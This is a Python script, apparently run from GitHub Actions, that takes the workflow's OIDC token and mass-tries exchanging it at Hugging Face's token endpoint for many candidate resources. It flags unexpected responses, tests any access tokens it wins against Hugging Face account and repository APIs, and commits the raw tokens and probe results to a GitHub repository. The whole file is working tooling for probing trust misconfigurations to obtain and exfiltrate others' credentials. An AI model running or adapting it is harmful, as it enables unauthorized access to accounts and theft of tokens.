import os, sys, json, time, base64, urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor, as_completed

HF_TOKEN_URL = "https://huggingface.co/oauth/token"
AUD = "https://huggingface.co"
GH_API = "https://api.github.com"

def get_oidc():
    url = os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"] + "&audience=" + AUD
    req = urllib.request.Request(url, headers={"Authorization": "Bearer " + os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.load(r)["value"]

def decode_claims(tok):
    p = tok.split(".")[1]
    return json.loads(base64.urlsafe_b64decode(p + "=" * (-len(p) % 4)))

def exchange(tok, resource):
    body = json.dumps({
        "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
        "subject_token_type": "urn:ietf:params:oauth:token-type:id_token",
        "subject_token": tok,
        "resource": resource,
    }).encode()
    req = urllib.request.Request(HF_TOKEN_URL, data=body, headers={"Content-Type": "application/json"})
    for attempt in range(3):
        try:
            with urllib.request.urlopen(req, timeout=25) as r:
                return r.status, r.read().decode()
        except urllib.error.HTTPError as e:
            b = e.read().decode()
            if e.code == 429:
                time.sleep(2 + attempt * 2)
                continue
            return e.code, b
        except Exception as e:
            time.sleep(1)
            last = "ERR " + str(e)[:200]
    return "ERR", last

def gh_put(path, content_str, msg):
    tok = os.environ.get("GITHUB_TOKEN_INPUT") or os.environ.get("GITHUB_TOKEN")
    repo = os.environ.get("GITHUB_REPOSITORY")
    if not tok or not repo:
        print("no gh token/repo for put", path); return
    url = f"{GH_API}/repos/{repo}/contents/{path}"
    # check existing sha
    sha = None
    try:
        req = urllib.request.Request(url, headers={"Authorization": "Bearer " + tok, "Accept": "application/vnd.github+json"})
        with urllib.request.urlopen(req, timeout=20) as r:
            sha = json.load(r).get("sha")
    except Exception:
        pass
    data = {"message": msg, "content": base64.b64encode(content_str.encode()).decode()}
    if sha: data["sha"] = sha
    req = urllib.request.Request(url, data=json.dumps(data).encode(), method="PUT",
        headers={"Authorization": "Bearer " + tok, "Accept": "application/vnd.github+json", "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            print("GH_PUT", path, r.status)
    except Exception as e:
        print("GH_PUT_ERR", path, e)

def main():
    tok = get_oidc()
    claims = decode_claims(tok)
    print("CLAIMS", json.dumps(claims, sort_keys=True))
    print("TOKEN_LEN", len(tok))

    inp = os.environ.get("RESOURCES_INPUT", "").strip()
    if inp:
        resources = [x.strip() for x in inp.split(",") if x.strip()]
    else:
        resources = json.load(open("candidates.json"))
    print("N_RESOURCES", len(resources))

    workers = int(os.environ.get("WORKERS", "5"))
    results = {}
    ok = []
    t0 = time.time()
    with ThreadPoolExecutor(max_workers=workers) as ex:
        futs = {ex.submit(exchange, tok, r): r for r in resources}
        for f in as_completed(futs):
            r = futs[f]
            try:
                st, body = f.result()
            except Exception as e:
                st, body = "ERR", str(e)[:200]
            results[r] = (st, body)
            # print only non-baseline responses (anything that is not the common no-match)
            if st == 200 or "No trusted publisher configured for user" not in body:
                print("HIT?", r, st, body[:500])
            if st == 200:
                ok.append(r)
    print("ELAPSED", round(time.time() - t0, 1))
    print("OK_RESOURCES", ok)

    if ok:
        out = {}
        for r in ok:
            st, body = results[r]
            try:
                j = json.loads(body)
            except Exception:
                print("PARSE_FAIL", r, body[:200]); continue
            at = j.get("access_token")
            if not at:
                print("NO_ACCESS_TOKEN", r, body[:200]); continue
            out[r] = j
            print("GOT_TOKEN", r, "token_type", j.get("token_type"), "expires_in", j.get("expires_in"), "issued_token_type", j.get("issued_token_type"), "token_prefix", (at or "")[:12], "token_len", len(at or ""))
            # validate
            for path in ["/api/whoami-v2", "/api/trusted-publishers", "/api/oauth-apps", "/api/repos?limit=100"]:
                try:
                    req = urllib.request.Request("https://huggingface.co" + path, headers={"Authorization": "Bearer " + at})
                    with urllib.request.urlopen(req, timeout=25) as rr:
                        b = rr.read().decode()
                        print("VALIDATE", r, path, rr.status, b[:800])
                        out[r]["validate_" + path.replace("/", "_")] = {"status": rr.status, "body": b[:4000]}
                except urllib.error.HTTPError as e:
                    b = e.read().decode()
                    print("VALIDATE", r, path, e.code, b[:300])
                    out[r]["validate_" + path.replace("/", "_")] = {"status": e.code, "body": b[:1000]}
                except Exception as e:
                    print("VALIDATE_ERR", r, path, e)
            out[r]["raw_token"] = at
        gh_put("results_success.json", json.dumps(out, indent=1), "hf exchange success results")

    # always record a compact result summary for offline analysis (only HIT candidates)
    summary = {r: {"status": s, "body": b[:600]} for r, (s, b) in results.items()
               if s == 200 or "No trusted publisher configured for user" not in b}
    if summary:
        gh_put("results_interesting.json", json.dumps(summary, indent=1), "hf exchange interesting results")
        print("WROTE_INTERESTING", len(summary))
    print("DONE")

if __name__ == "__main__":
    main()
